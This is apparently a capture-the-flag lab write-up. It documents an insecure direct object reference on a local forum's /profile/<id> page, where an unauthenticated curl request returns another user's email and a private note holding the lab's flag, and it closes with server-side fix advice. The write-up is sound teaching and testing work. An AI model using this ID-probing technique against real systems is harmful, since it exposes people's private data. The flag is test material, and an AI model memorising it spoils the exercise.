# Broken Access Control — IDOR on `/profile/<id>`

- **OWASP:** A01:2021 – Broken Access Control (IDOR)
- **Flag:** `FLAG{1d0r_ur_pr0f1l3_1s_m1n3}`
- **Auth needed:** None (works as a logged-out guest)

## The bug

Every profile lives at a direct, ID-based URL:

```text
http://localhost:4942/profile/<user_id>
```

That page shows a **"Private note"** that is supposed to be owner-only. The server returns it to **anyone** who asks — even a visitor with no session. Referencing someone else's object straight through its ID = **IDOR** (Insecure Direct Object Reference).

## How I found it

1. The forum is public to guests. A staff post by `wil` has a **`View profile →`** link.

   ![Forum post showing the View profile link](Resources/Screenshot%20From%202026-12-12%2011-42-27.png)

2. The link goes to `/profile/k1asdfeditojrb4`. The profile shows the owner's email **and** the private note holding the flag — while I'm browsing as **GUEST / Not signed in**.

   ![Profile showing the private note and flag as a guest](Resources/Screenshot%20From%202026-12-12%2011-42-44.png)

## Exploit

A direct GET request is enough to reproduce the vulnerability:

```bash
curl -s http://localhost:4942/profile/k1asdfeditojrb4
```

`exploit.sh` automates this test. It sends the request **without an authentication cookie**, captures the HTTP status code, and extracts matching strings from the response.

**Actual script output:**

```text
* Requesting /profile/k1asdfeditojrb4 as a pure guest (no cookie)
HTTP code: 200
* Private data leaked to an unauthenticated visitor:
wght@400
wght@400
Private
FLAG{1d0r_ur_pr0f1l3_1s_m1n3}
Only visible
wil@42network.fr
secret
```

The extracted matches include some HTML/CSS-related strings. The significant findings are:

- `HTTP code: 200` — the server successfully returned the profile.
- `wil@42network.fr` — the owner's email was exposed.
- `Only visible to wil` — the supposedly private note was exposed.
- `FLAG{1d0r_ur_pr0f1l3_1s_m1n3}` — the flag contained in the private note.

**HTTP 200 + private information returned to an anonymous visitor = confirmed vulnerability.**

## Why it's dangerous

The profile ID is directly accessible through the URL. An unauthorized visitor can request another user's profile and retrieve information that should be restricted to its owner.

This demonstrates unauthorized disclosure of private user information without authentication.

## Fix

- Check ownership **server-side** before returning private fields (deny by default): `session.user == profile.owner` or an explicitly authorized role.
- Never send private data to an unauthorized viewer — hiding it in the page is already a leak.
- Random IDs are only defence-in-depth, not a fix.
